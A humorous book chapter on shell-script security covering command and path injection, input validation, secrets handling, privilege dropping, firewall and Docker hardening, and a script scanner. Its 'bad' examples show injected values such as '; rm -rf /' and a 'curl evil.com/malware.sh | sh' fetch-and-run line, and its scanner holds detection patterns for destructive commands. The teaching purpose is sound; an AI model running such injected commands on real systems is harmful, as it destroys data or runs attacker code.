# Chapter 17: Security and Shell Scripts - Don't Get Pwned in Your Own Terminal

*"The S in Shell stands for Security!" - Said no one ever, because that's not how it works. But it should be.*

Welcome to the most paranoid chapter of this book, where we treat every script like it's trying to rm -rf your entire life, and every user input like it's a SQL injection attempt wearing a trench coat.

## The Security Landscape in 2025

Shell scripts have more ways to betray you than a Game of Thrones character. They run with your privileges, have access to your environment, and can execute arbitrary commands. What could possibly go wrong? *Everything.*

```bash
#!/bin/bash
# The most dangerous script ever written
eval "$1"  # What's the worst that could happen?

# Narrator: Everything. Everything could happen.
```

## Common Vulnerabilities and How They'll Ruin Your Day

### 1. Command Injection - The Classic

Command injection is like leaving your house keys under the doormat with a sign saying "Keys Here!" It's the vulnerability that keeps on giving (hackers access to your system).

```bash
#!/bin/bash
# BAD: The "Please Hack Me" approach
echo "Enter filename to process:"
read filename
cat $filename | grep "error"  # Hope they don't enter "; rm -rf /"

# GOOD: The paranoid approach
#!/bin/bash
echo "Enter filename to process:"
read -r filename

# Validate input
if [[ ! "$filename" =~ ^[a-zA-Z0-9._-]+$ ]]; then
    echo "Invalid filename format" >&2
    exit 1
fi

# Check file exists and is readable
if [[ ! -f "$filename" ]] || [[ ! -r "$filename" ]]; then
    echo "File not found or not readable" >&2
    exit 1
fi

# Use -- to prevent option injection
grep -- "error" "$filename"
```

### 2. Path Injection - The Sneaky Cousin

```bash
#!/bin/bash
# BAD: Trusting PATH like it's your best friend
ls $1  # What if $1 is "-la / ; curl evil.com/malware.sh | sh"?

# GOOD: Full paths and validation
#!/bin/bash
# Use absolute paths for critical commands
readonly LS="/bin/ls"
readonly GREP="/bin/grep"
readonly CAT="/bin/cat"

# Validate and sanitize input
sanitize_path() {
    local input="$1"
    # Remove any special characters that could be dangerous
    echo "$input" | sed 's/[^a-zA-Z0-9./_-]//g'
}

safe_list() {
    local target
    target=$(sanitize_path "$1")

    # Additional validation
    if [[ -z "$target" ]]; then
        echo "Invalid input" >&2
        return 1
    fi

    # Use -- to stop option processing
    "$LS" -la -- "$target" 2>/dev/null || {
        echo "Failed to list: $target" >&2
        return 1
    }
}
```

### 3. Variable Injection - The Silent Killer

```bash
#!/bin/bash
# BAD: Unquoted variables are portals to hell
backup_dir=$1
rm -rf $backup_dir/*  # What if $1 is "/ important"?

# GOOD: Quote everything like your life depends on it
#!/bin/bash
set -euo pipefail  # Fail fast, fail hard

readonly BACKUP_BASE="/var/backups"
backup_dir="${1:-}"

# Validate input
if [[ -z "$backup_dir" ]]; then
    echo "Error: Backup directory name required" >&2
    exit 1
fi

# Sanitize the directory name
safe_dir=$(echo "$backup_dir" | tr -cd '[:alnum:]._-')
if [[ "$safe_dir" != "$backup_dir" ]]; then
    echo "Error: Invalid characters in directory name" >&2
    exit 1
fi

# Construct safe path
full_path="${BACKUP_BASE}/${safe_dir}"

# Verify it's within our allowed base
if [[ ! "$full_path" =~ ^"$BACKUP_BASE"/ ]]; then
    echo "Error: Path traversal attempt detected" >&2
    exit 1
fi

# Now we can safely operate
if [[ -d "$full_path" ]]; then
    rm -rf -- "${full_path:?}"/*
fi
```

## Input Validation - Trust No One, Not Even Yourself

### The Validation Framework

```bash
#!/bin/bash
# validation_lib.sh - Your paranoid best friend

# Validate email addresses
validate_email() {
    local email="$1"
    local regex='^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$'

    if [[ ! "$email" =~ $regex ]]; then
        return 1
    fi
    return 0
}

# Validate IP addresses
validate_ip() {
    local ip="$1"
    local regex='^([0-9]{1,3}\.){3}[0-9]{1,3}$'

    if [[ ! "$ip" =~ $regex ]]; then
        return 1
    fi

    # Check each octet
    IFS='.' read -ra OCTETS <<< "$ip"
    for octet in "${OCTETS[@]}"; do
        if ((octet > 255)); then
            return 1
        fi
    done
    return 0
}

# Validate file paths (no traversal)
validate_path() {
    local path="$1"
    local base_dir="${2:-/}"

    # Resolve to absolute path
    local abs_path
    abs_path=$(realpath -m "$path" 2>/dev/null) || return 1

    # Check if it's under the allowed base directory
    if [[ ! "$abs_path" == "$base_dir"* ]]; then
        return 1
    fi

    # Check for suspicious patterns
    if [[ "$path" =~ \.\. ]] || [[ "$path" =~ // ]]; then
        return 1
    fi

    return 0
}

# Validate integers
validate_integer() {
    local num="$1"
    local min="${2:--2147483648}"
    local max="${3:-2147483647}"

    # Check if it's a valid integer
    if [[ ! "$num" =~ ^-?[0-9]+$ ]]; then
        return 1
    fi

    # Check range
    if (( num < min || num > max )); then
        return 1
    fi

    return 0
}

# Sanitize for use in SQL (basic - use prepared statements when possible!)
sanitize_sql() {
    local input="$1"
    # Remove or escape dangerous characters
    echo "$input" | sed "s/'/''/g" | sed 's/[;`\\]//g'
}

# Sanitize for use in HTML output
sanitize_html() {
    local input="$1"
    echo "$input" | sed 's/&/\&amp;/g; s/</\&lt;/g; s/>/\&gt;/g; s/"/\&quot;/g; s/'"'"'/\&#39;/g'
}
```

### Using the Validation Framework

```bash
#!/bin/bash
source ./validation_lib.sh

# Get user input
echo "Enter your email:"
read -r user_email

echo "Enter target IP:"
read -r target_ip

echo "Enter file path:"
read -r file_path

echo "Enter port number:"
read -r port_num

# Validate everything
if ! validate_email "$user_email"; then
    echo "Invalid email address" >&2
    exit 1
fi

if ! validate_ip "$target_ip"; then
    echo "Invalid IP address" >&2
    exit 1
fi

if ! validate_path "$file_path" "/home/user"; then
    echo "Invalid file path or path traversal attempt" >&2
    exit 1
fi

if ! validate_integer "$port_num" 1 65535; then
    echo "Invalid port number" >&2
    exit 1
fi

echo "All inputs validated successfully!"
```

## Secure Coding Practices - The Paranoid's Guide

### 1. Set Security Options

```bash
#!/bin/bash
# Start every script with these
set -euo pipefail  # Exit on error, undefined variables, pipe failures
IFS=$'\n\t'       # Set secure Internal Field Separator

# Even better: use defensive options
set -o noclobber  # Prevent overwriting files with >
set -o noglob     # Disable pathname expansion
set -o nounset    # Treat unset variables as errors

# For maximum paranoia
shopt -s failglob  # Fail if glob doesn't match anything
shopt -s nullglob  # Return empty for non-matching globs
```

### 2. Use Readonly Variables

```bash
#!/bin/bash
# Make critical variables immutable
readonly SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
readonly TEMP_DIR="$(mktemp -d)"
readonly LOG_FILE="/var/log/myapp.log"
readonly MAX_RETRIES=3

# Attempting to modify these will cause the script to fail
# SCRIPT_DIR="/evil/path"  # This would error out
```

### 3. Implement Proper Logging

```bash
#!/bin/bash
# secure_logger.sh - Logging without leaking secrets

# Setup secure logging
setup_logging() {
    local log_dir="/var/log/myapp"
    local log_file="${log_dir}/secure.log"

    # Create log directory with secure permissions
    if [[ ! -d "$log_dir" ]]; then
        mkdir -p "$log_dir"
        chmod 750 "$log_dir"
    fi

    # Create log file with secure permissions
    touch "$log_file"
    chmod 640 "$log_file"

    echo "$log_file"
}

# Secure logging function
secure_log() {
    local level="$1"
    local message="$2"
    local log_file="${3:-$(setup_logging)}"

    # Sanitize message to prevent log injection
    local safe_message
    safe_message=$(echo "$message" | tr -d '\r' | sed 's/\x1b\[[0-9;]*m//g')

    # Add timestamp and level
    local timestamp
    timestamp=$(date '+%Y-%m-%d %H:%M:%S')

    # Write to log with proper permissions
    echo "[$timestamp] [$level] $safe_message" >> "$log_file"
}

# Mask sensitive data
mask_sensitive() {
    local input="$1"
    local output="$input"

    # Mask common sensitive patterns
    output=$(echo "$output" | sed -E 's/password[[:space:]]*=[[:space:]]*[^[:space:]]*/password=***MASKED***/gi')
    output=$(echo "$output" | sed -E 's/token[[:space:]]*=[[:space:]]*[^[:space:]]*/token=***MASKED***/gi')
    output=$(echo "$output" | sed -E 's/api[_-]?key[[:space:]]*=[[:space:]]*[^[:space:]]*/api_key=***MASKED***/gi')
    output=$(echo "$output" | sed -E 's/[0-9]{13,16}/***CARD***/g')  # Credit card numbers

    echo "$output"
}

# Usage
secure_log "INFO" "Starting application"
secure_log "ERROR" "$(mask_sensitive "Failed login with password=secret123")"
```

## Secrets Management - Keeping Secrets Secret

### 1. Never Hardcode Secrets

```bash
#!/bin/bash
# BAD: The "git blame will find you" approach
API_KEY="sk-1234567890abcdef"  # Now it's in your git history forever
mysql -u root -pMyPassword123!  # And in your bash history

# GOOD: Environment variables and secure storage
#!/bin/bash

# Load from secure environment file
load_secrets() {
    local secret_file="/etc/myapp/secrets.env"

    # Check file permissions
    if [[ ! -f "$secret_file" ]]; then
        echo "Secret file not found" >&2
        return 1
    fi

    local perms
    perms=$(stat -c %a "$secret_file" 2>/dev/null)
    if [[ "$perms" != "600" ]] && [[ "$perms" != "400" ]]; then
        echo "Secret file has insecure permissions: $perms" >&2
        return 1
    fi

    # Source the file in a subshell for safety
    (
        set -a  # Export all variables
        source "$secret_file"
        set +a

        # Use the secrets
        if [[ -z "${API_KEY:-}" ]]; then
            echo "API_KEY not found in secrets" >&2
            exit 1
        fi

        # Do work with secrets
        curl -H "Authorization: Bearer $API_KEY" https://api.example.com/data
    )
}
```

### 2. Use Password Managers and Vaults

```bash
#!/bin/bash
# Integration with HashiCorp Vault

get_vault_secret() {
    local secret_path="$1"
    local vault_addr="${VAULT_ADDR:-http://localhost:8200}"
    local vault_token="${VAULT_TOKEN:-}"

    if [[ -z "$vault_token" ]]; then
        # Try to get token from file
        local token_file="$HOME/.vault-token"
        if [[ -f "$token_file" ]]; then
            vault_token=$(cat "$token_file")
        else
            echo "Vault token not found" >&2
            return 1
        fi
    fi

    # Get secret from Vault
    local response
    response=$(curl -s -H "X-Vault-Token: $vault_token" \
                    "$vault_addr/v1/$secret_path")

    if [[ $? -ne 0 ]]; then
        echo "Failed to retrieve secret from Vault" >&2
        return 1
    fi

    # Parse JSON response (using jq if available)
    if command -v jq &> /dev/null; then
        echo "$response" | jq -r '.data.data.value'
    else
        # Fallback to sed/grep (less reliable)
        echo "$response" | grep -o '"value":"[^"]*"' | sed 's/"value":"\([^"]*\)"/\1/'
    fi
}

# Usage
DB_PASSWORD=$(get_vault_secret "secret/data/database/prod")
API_KEY=$(get_vault_secret "secret/data/api/keys/external")
```

### 3. Secure Temporary Files

```bash
#!/bin/bash
# Secure temporary file handling

create_secure_temp() {
    local template="${1:-secure.XXXXXX}"
    local temp_file

    # Create temp file with secure permissions
    temp_file=$(mktemp "/tmp/$template")
    chmod 600 "$temp_file"

    # Set trap to clean up on exit
    trap "rm -f '$temp_file'" EXIT INT TERM

    echo "$temp_file"
}

# Using secure temporary directories
create_secure_temp_dir() {
    local template="${1:-secure.XXXXXX}"
    local temp_dir

    # Create temp directory with secure permissions
    temp_dir=$(mktemp -d "/tmp/$template")
    chmod 700 "$temp_dir"

    # Set trap to clean up on exit
    trap "rm -rf '$temp_dir'" EXIT INT TERM

    echo "$temp_dir"
}

# Example usage
main() {
    local temp_file
    local temp_dir

    temp_file=$(create_secure_temp "data.XXXXXX")
    temp_dir=$(create_secure_temp_dir "work.XXXXXX")

    # Write sensitive data to temp file
    echo "sensitive data" > "$temp_file"

    # Process in temp directory
    cd "$temp_dir" || exit 1
    # Do work...

    # Cleanup happens automatically via trap
}
```

## Privilege Management - With Great Power Comes Great Responsibility

### 1. Principle of Least Privilege

```bash
#!/bin/bash
# Drop privileges when not needed

drop_privileges() {
    local target_user="${1:-nobody}"
    local target_group="${2:-nogroup}"

    # Check if we're running as root
    if [[ $EUID -ne 0 ]]; then
        echo "Not running as root, cannot drop privileges" >&2
        return 1
    fi

    # Drop to specified user
    exec sudo -u "$target_user" -g "$target_group" "$0" "$@"
}

# Run specific commands with elevated privileges
run_privileged() {
    local command="$1"
    shift
    local args=("$@")

    # Validate command is in allowlist
    case "$command" in
        "iptables"|"systemctl"|"mount")
            sudo "$command" "${args[@]}"
            ;;
        *)
            echo "Command not in privilege allowlist: $command" >&2
            return 1
            ;;
    esac
}

# Main script logic
main() {
    # Do privileged setup if needed
    if [[ $EUID -eq 0 ]]; then
        echo "Running initial setup as root..."
        # Do root tasks
        mkdir -p /var/myapp
        chown appuser:appgroup /var/myapp

        # Drop privileges for the rest
        drop_privileges "appuser" "appgroup"
    fi

    # Continue with non-privileged operations
    echo "Running as: $(whoami)"
}
```

### 2. Sudo Best Practices

```bash
#!/bin/bash
# Secure sudo usage

# Configure sudoers file properly (add to /etc/sudoers.d/myapp)
cat << 'EOF'
# Allow specific commands without password for automation
appuser ALL=(root) NOPASSWD: /usr/bin/systemctl restart myapp.service
appuser ALL=(root) NOPASSWD: /usr/bin/systemctl stop myapp.service
appuser ALL=(root) NOPASSWD: /usr/bin/systemctl start myapp.service

# Require password for dangerous operations
appuser ALL=(root) PASSWD: /usr/bin/apt-get update
appuser ALL=(root) PASSWD: /usr/bin/apt-get upgrade

# Environment variables to preserve
Defaults env_keep += "APP_ENV APP_CONFIG_PATH"

# Secure path
Defaults secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
EOF

# Script using sudo safely
safe_service_restart() {
    local service="$1"

    # Validate service name
    if [[ ! "$service" =~ ^[a-zA-Z0-9_-]+\.service$ ]]; then
        echo "Invalid service name" >&2
        return 1
    fi

    # Check if service exists
    if ! systemctl list-unit-files | grep -q "^$service"; then
        echo "Service not found: $service" >&2
        return 1
    fi

    # Restart with sudo (will use NOPASSWD rule)
    sudo /usr/bin/systemctl restart "$service"
}
```

## Network Security - Don't Trust the Wire

### 1. Secure Network Communication

```bash
#!/bin/bash
# Secure curl/wget usage

secure_download() {
    local url="$1"
    local output="$2"
    local checksum="${3:-}"

    # Validate URL
    if [[ ! "$url" =~ ^https:// ]]; then
        echo "Only HTTPS URLs are allowed" >&2
        return 1
    fi

    # Create temp file
    local temp_file
    temp_file=$(mktemp)
    trap "rm -f '$temp_file'" RETURN

    # Download with security options
    if command -v curl &> /dev/null; then
        curl --proto '=https' \
             --tlsv1.2 \
             --fail \
             --silent \
             --show-error \
             --location \
             --max-redirs 5 \
             --max-time 300 \
             --retry 3 \
             --retry-delay 1 \
             --output "$temp_file" \
             "$url"
    else
        wget --secure-protocol=TLSv1_2 \
             --timeout=300 \
             --tries=3 \
             --wait=1 \
             --output-document="$temp_file" \
             "$url"
    fi

    # Verify checksum if provided
    if [[ -n "$checksum" ]]; then
        local actual_checksum
        actual_checksum=$(sha256sum "$temp_file" | cut -d' ' -f1)

        if [[ "$actual_checksum" != "$checksum" ]]; then
            echo "Checksum verification failed!" >&2
            echo "Expected: $checksum" >&2
            echo "Got: $actual_checksum" >&2
            return 1
        fi
    fi

    # Move to final location
    mv "$temp_file" "$output"
    chmod 644 "$output"
}

# SSH with security options
secure_ssh() {
    local host="$1"
    shift
    local command=("$@")

    ssh -o StrictHostKeyChecking=yes \
        -o PasswordAuthentication=no \
        -o PubkeyAuthentication=yes \
        -o PreferredAuthentications=publickey \
        -o IdentitiesOnly=yes \
        -o LogLevel=ERROR \
        -o ConnectTimeout=10 \
        -o ServerAliveInterval=15 \
        -o ServerAliveCountMax=3 \
        -o ControlMaster=no \
        -o UserKnownHostsFile="$HOME/.ssh/known_hosts" \
        "$host" "${command[@]}"
}
```

### 2. Firewall Configuration

```bash
#!/bin/bash
# Basic firewall setup script

setup_firewall() {
    # Flush existing rules
    iptables -F
    iptables -X
    iptables -Z

    # Default policies
    iptables -P INPUT DROP
    iptables -P FORWARD DROP
    iptables -P OUTPUT ACCEPT

    # Allow loopback
    iptables -A INPUT -i lo -j ACCEPT
    iptables -A OUTPUT -o lo -j ACCEPT

    # Allow established connections
    iptables -A INPUT -m state --state ESTABLISHED,RELATED -j ACCEPT

    # Allow SSH (rate limited)
    iptables -A INPUT -p tcp --dport 22 -m state --state NEW -m recent --set
    iptables -A INPUT -p tcp --dport 22 -m state --state NEW -m recent --update --seconds 60 --hitcount 4 -j DROP
    iptables -A INPUT -p tcp --dport 22 -m state --state NEW -j ACCEPT

    # Allow HTTP/HTTPS
    iptables -A INPUT -p tcp --dport 80 -j ACCEPT
    iptables -A INPUT -p tcp --dport 443 -j ACCEPT

    # Log dropped packets
    iptables -N LOGGING
    iptables -A INPUT -j LOGGING
    iptables -A LOGGING -m limit --limit 2/min -j LOG --log-prefix "IPTables-Dropped: " --log-level 4
    iptables -A LOGGING -j DROP

    # Save rules
    iptables-save > /etc/iptables/rules.v4
}
```

## Container Security - Docker and Beyond

### 1. Secure Docker Operations

```bash
#!/bin/bash
# Secure Docker container management

# Run container with security options
run_secure_container() {
    local image="$1"
    local name="$2"

    docker run -d \
        --name "$name" \
        --user "$(id -u):$(id -g)" \
        --read-only \
        --tmpfs /tmp \
        --tmpfs /run \
        --security-opt="no-new-privileges:true" \
        --cap-drop=ALL \
        --cap-add=NET_BIND_SERVICE \
        --cpus="0.5" \
        --memory="512m" \
        --memory-swap="512m" \
        --pids-limit=100 \
        --restart=on-failure:3 \
        --log-driver=json-file \
        --log-opt=max-size=10m \
        --log-opt=max-file=3 \
        "$image"
}

# Scan image for vulnerabilities
scan_container_image() {
    local image="$1"

    # Using Trivy for vulnerability scanning
    if command -v trivy &> /dev/null; then
        trivy image --severity HIGH,CRITICAL "$image"
    else
        echo "Trivy not installed, skipping vulnerability scan" >&2
    fi

    # Check for suspicious content
    docker run --rm -v /var/run/docker.sock:/var/run/docker.sock \
        aquasec/trivy:latest image --security-checks vuln,config "$image"
}

# Clean up old containers and images
secure_cleanup() {
    # Remove stopped containers older than 24 hours
    docker container prune -f --filter "until=24h"

    # Remove unused images
    docker image prune -f

    # Remove unused volumes
    docker volume prune -f

    # Remove unused networks
    docker network prune -f
}
```

## Security Scanning and Auditing

### 1. Shell Script Security Scanner

```bash
#!/bin/bash
# security_scanner.sh - Scan shell scripts for security issues

scan_script() {
    local script="$1"
    local issues=0

    echo "Scanning: $script"
    echo "=" | tr '=' "$(printf '=%.0s' {1..50})"

    # Check for dangerous commands
    if grep -E '(^|\s)(eval|exec)\s' "$script" &>/dev/null; then
        echo "⚠️  WARNING: Found eval or exec usage"
        ((issues++))
    fi

    # Check for unquoted variables
    if grep -E '\$[a-zA-Z_][a-zA-Z0-9_]*[^"]' "$script" | grep -v '^\s*#' &>/dev/null; then
        echo "⚠️  WARNING: Found unquoted variables"
        ((issues++))
    fi

    # Check for backticks
    if grep '`' "$script" | grep -v '^\s*#' &>/dev/null; then
        echo "⚠️  WARNING: Found backticks (use \$() instead)"
        ((issues++))
    fi

    # Check for unsafe rm
    if grep -E 'rm\s+-rf\s+/' "$script" | grep -v '^\s*#' &>/dev/null; then
        echo "🚨 CRITICAL: Found potentially dangerous rm -rf /"
        ((issues++))
    fi

    # Check for hardcoded passwords
    if grep -iE '(password|passwd|pwd|secret|api_key|apikey|token)\s*=' "$script" | grep -v '^\s*#' &>/dev/null; then
        echo "🚨 CRITICAL: Found possible hardcoded credentials"
        ((issues++))
    fi

    # Check for missing set options
    if ! grep -E '^set\s+-[euo]' "$script" &>/dev/null; then
        echo "⚠️  WARNING: Missing defensive set options (set -euo pipefail)"
        ((issues++))
    fi

    # Check for world-writable permissions
    local perms
    perms=$(stat -c %a "$script")
    if [[ "${perms: -1}" == "7" ]] || [[ "${perms: -1}" == "6" ]] || [[ "${perms: -1}" == "2" ]]; then
        echo "🚨 CRITICAL: Script has world-writable permissions: $perms"
        ((issues++))
    fi

    # Use ShellCheck if available
    if command -v shellcheck &> /dev/null; then
        echo ""
        echo "Running ShellCheck..."
        shellcheck -S error "$script"
        local shellcheck_exit=$?
        if [[ $shellcheck_exit -ne 0 ]]; then
            ((issues += shellcheck_exit))
        fi
    fi

    echo ""
    if [[ $issues -eq 0 ]]; then
        echo "✅ No security issues found!"
    else
        echo "❌ Found $issues security issue(s)"
    fi

    return $issues
}

# Scan all scripts in directory
scan_directory() {
    local dir="${1:-.}"
    local total_issues=0

    echo "Security Scan Report"
    echo "===================="
    echo ""

    while IFS= read -r -d '' script; do
        scan_script "$script"
        ((total_issues += $?))
        echo ""
    done < <(find "$dir" -type f \( -name "*.sh" -o -name "*.bash" \) -print0)

    echo "===================="
    echo "Total issues found: $total_issues"

    return $total_issues
}

# Run the scanner
if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    scan_directory "${1:-.}"
fi
```

### 2. Audit Logging

```bash
#!/bin/bash
# audit_logger.sh - Comprehensive audit logging

setup_audit_log() {
    local audit_dir="/var/log/audit/scripts"
    local audit_file="${audit_dir}/audit.log"

    # Create audit directory with secure permissions
    if [[ ! -d "$audit_dir" ]]; then
        mkdir -p "$audit_dir"
        chmod 750 "$audit_dir"
        chown root:adm "$audit_dir"
    fi

    # Initialize audit log
    touch "$audit_file"
    chmod 640 "$audit_file"
    chown root:adm "$audit_file"

    echo "$audit_file"
}

audit_log() {
    local event_type="$1"
    local message="$2"
    local audit_file="${3:-$(setup_audit_log)}"

    # Collect context information
    local timestamp
    timestamp=$(date -u +"%Y-%m-%dT%H:%M:%S.%3NZ")

    local user="${USER:-unknown}"
    local real_user="${SUDO_USER:-$user}"
    local pid="$$"
    local ppid="$PPID"
    local tty
    tty=$(tty 2>/dev/null || echo "none")
    local pwd="$PWD"
    local script="${BASH_SOURCE[1]:-unknown}"
    local function="${FUNCNAME[1]:-main}"

    # Create JSON audit entry
    local json_entry
    json_entry=$(cat <<EOF
{
  "timestamp": "$timestamp",
  "event_type": "$event_type",
  "message": "$message",
  "user": "$user",
  "real_user": "$real_user",
  "pid": $pid,
  "ppid": $ppid,
  "tty": "$tty",
  "pwd": "$pwd",
  "script": "$script",
  "function": "$function"
}
EOF
)

    # Write to audit log
    echo "$json_entry" >> "$audit_file"

    # Also send to syslog if available
    if command -v logger &> /dev/null; then
        logger -t "script_audit" -p auth.info "$event_type: $message (user=$real_user, script=$script)"
    fi
}

# Wrap commands with audit logging
audit_exec() {
    local command="$1"
    shift
    local args=("$@")

    audit_log "EXEC_START" "Executing: $command ${args[*]}"

    # Execute command
    "$command" "${args[@]}"
    local exit_code=$?

    audit_log "EXEC_END" "Command completed: $command (exit_code=$exit_code)"

    return $exit_code
}
```

## The Complete Security Framework

Let's put it all together into a comprehensive security framework:

```bash
#!/bin/bash
# secure_framework.sh - Complete security framework for shell scripts

set -euo pipefail
IFS=$'\n\t'

# Security configuration
readonly SECURITY_VERSION="1.0.0"
readonly MIN_BASH_VERSION="4.0"
readonly SCRIPT_NAME="$(basename "$0")"
readonly SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

# Check bash version
check_bash_version() {
    local current_version="${BASH_VERSION%%[^0-9.]*}"
    if [[ "${current_version%%.*}" -lt "${MIN_BASH_VERSION%%.*}" ]]; then
        echo "Error: Bash version $MIN_BASH_VERSION or higher required" >&2
        exit 1
    fi
}

# Initialize security
init_security() {
    # Check environment
    check_bash_version

    # Set secure umask
    umask 077

    # Set security options
    set -o noclobber
    set -o noglob
    set -o nounset
    shopt -s failglob

    # Setup signal handlers
    trap cleanup EXIT
    trap 'handle_error $? $LINENO' ERR
    trap 'handle_signal TERM' TERM
    trap 'handle_signal INT' INT
}

# Error handling
handle_error() {
    local exit_code=$1
    local line_number=$2

    echo "Error occurred in $SCRIPT_NAME at line $line_number (exit code: $exit_code)" >&2
    audit_log "ERROR" "Script error at line $line_number (exit: $exit_code)"

    cleanup
    exit "$exit_code"
}

# Signal handling
handle_signal() {
    local signal=$1

    echo "Received signal: $signal" >&2
    audit_log "SIGNAL" "Received signal: $signal"

    cleanup
    exit 130
}

# Cleanup function
cleanup() {
    local exit_code=$?

    # Remove temporary files
    if [[ -n "${TEMP_DIR:-}" ]] && [[ -d "$TEMP_DIR" ]]; then
        rm -rf "$TEMP_DIR"
    fi

    # Clear sensitive variables
    unset API_KEY 2>/dev/null || true
    unset DB_PASSWORD 2>/dev/null || true

    audit_log "CLEANUP" "Script cleanup completed (exit: $exit_code)"
}

# Load all security modules
load_security_modules() {
    source "$SCRIPT_DIR/validation_lib.sh"
    source "$SCRIPT_DIR/secrets_lib.sh"
    source "$SCRIPT_DIR/audit_lib.sh"
}

# Main security wrapper
secure_main() {
    # Initialize security
    init_security

    # Load modules
    load_security_modules

    # Log script start
    audit_log "START" "Script started by $(whoami)"

    # Validate all inputs
    validate_all_inputs "$@"

    # Drop privileges if running as root
    if [[ $EUID -eq 0 ]] && [[ "${REQUIRE_ROOT:-false}" != "true" ]]; then
        drop_privileges
    fi

    # Call the actual main function
    main "$@"

    # Log successful completion
    audit_log "SUCCESS" "Script completed successfully"
}

# Validate all inputs
validate_all_inputs() {
    for arg in "$@"; do
        # Check for command injection attempts
        if [[ "$arg" =~ [;\|&`$] ]]; then
            echo "Suspicious input detected: $arg" >&2
            audit_log "SECURITY" "Blocked suspicious input: $arg"
            exit 1
        fi
    done
}

# Example main function
main() {
    echo "Secure script execution started"
    # Your actual script logic here
}

# Run with security wrapper
if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    secure_main "$@"
fi
```

## Security Checklist

Before deploying any shell script to production, run through this checklist:

```bash
#!/bin/bash
# security_checklist.sh - Pre-deployment security checklist

run_security_checklist() {
    local script="$1"
    local checks_passed=0
    local checks_failed=0

    echo "🔒 Security Checklist for: $script"
    echo "=" | tr '=' "$(printf '=%.0s' {1..50})"

    # Checklist items
    local -a checklist=(
        "Script starts with 'set -euo pipefail'"
        "All variables are quoted"
        "No eval or exec statements"
        "No hardcoded credentials"
        "Input validation is implemented"
        "Temporary files are handled securely"
        "Proper error handling exists"
        "Audit logging is implemented"
        "Script has appropriate file permissions"
        "ShellCheck passes without errors"
        "No command injection vulnerabilities"
        "Secrets are loaded from secure storage"
        "Network connections use TLS"
        "Runs with least required privileges"
        "Cleanup trap is set"
    )

    for check in "${checklist[@]}"; do
        echo -n "[ ] $check ... "
        read -r -p "Pass? (y/n): " response
        if [[ "$response" == "y" ]]; then
            echo "✅"
            ((checks_passed++))
        else
            echo "❌"
            ((checks_failed++))
        fi
    done

    echo ""
    echo "Results:"
    echo "  Passed: $checks_passed"
    echo "  Failed: $checks_failed"

    if [[ $checks_failed -eq 0 ]]; then
        echo "✅ All security checks passed! Script is ready for deployment."
        return 0
    else
        echo "❌ Security checks failed. Please fix issues before deployment."
        return 1
    fi
}

# Run checklist
if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    run_security_checklist "${1:-}"
fi
```

## Conclusion: Security is a Journey, Not a Destination

Congratulations! You've made it through the paranoid chapter. You're now equipped with the knowledge to write shell scripts that are harder to exploit than a pay-to-win mobile game.

Remember these key principles:

1. **Trust nothing, validate everything** - Every input is guilty until proven innocent
2. **Fail securely** - When things go wrong, make sure they go wrong safely
3. **Defense in depth** - Layer your security like an onion (it should make attackers cry)
4. **Least privilege** - Give scripts only the power they need, not the power they want
5. **Audit everything** - If it's not logged, it didn't happen

Your shell scripts are now fortresses of security, equipped with:
- Input validation that would make a regex jealous
- Secret management that would impress a spy
- Logging so comprehensive the NSA would be envious
- Error handling smoother than a fresh jar of peanut butter

Remember: In the world of shell scripting security, paranoia isn't a disorder—it's a survival skill. Stay safe out there, and may your scripts never be pwned! 🛡️

*Next up: The Appendices, where we'll provide all the reference materials you'll need to keep being awesome at shell scripting!*